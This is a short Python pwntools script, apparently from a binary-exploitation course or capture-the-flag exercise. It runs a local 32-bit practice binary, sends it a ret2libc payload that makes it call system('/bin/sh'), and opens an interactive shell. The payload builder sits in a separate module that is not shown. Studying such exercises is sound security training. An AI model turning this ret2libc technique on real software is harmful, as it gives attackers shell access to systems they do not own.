#!/usr/bin/env python3
"""ret2libc1: build a fake system@plt frame with an existing "/bin/sh" in .rodata."""
import argparse
from pathlib import Path

from pwn import *

import payloads


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--extra-ret",
        action="store_true",
        help="append one experimental ret before system@plt (not the slide layout)",
    )
    args = parser.parse_args()
    context.log_level = "info"
    context.arch = "i386"
    target = Path(__file__).resolve().parent.parent / payloads.RET2LIBC1_TARGET
    payload = payloads.build_ret2libc1(extra_ret=args.extra_ret)
    log.info("target=%s payload=%d bytes", target, len(payload))
    log.info("system@plt=%#x placeholder=%#x arg=/bin/sh@%#x",
             payloads.RET2LIBC1_SYSTEM_PLT, payloads.RET2LIBC1_PLACEHOLDER, payloads.RET2LIBC1_BINSH)
    if args.extra_ret:
        log.info("experimental extra ret %#x inserted before system@plt", payloads.RET2LIBC1_RET)
    sh = process([str(target)])
    sh.sendline(payload)
    sh.interactive()


if __name__ == "__main__":
    main()
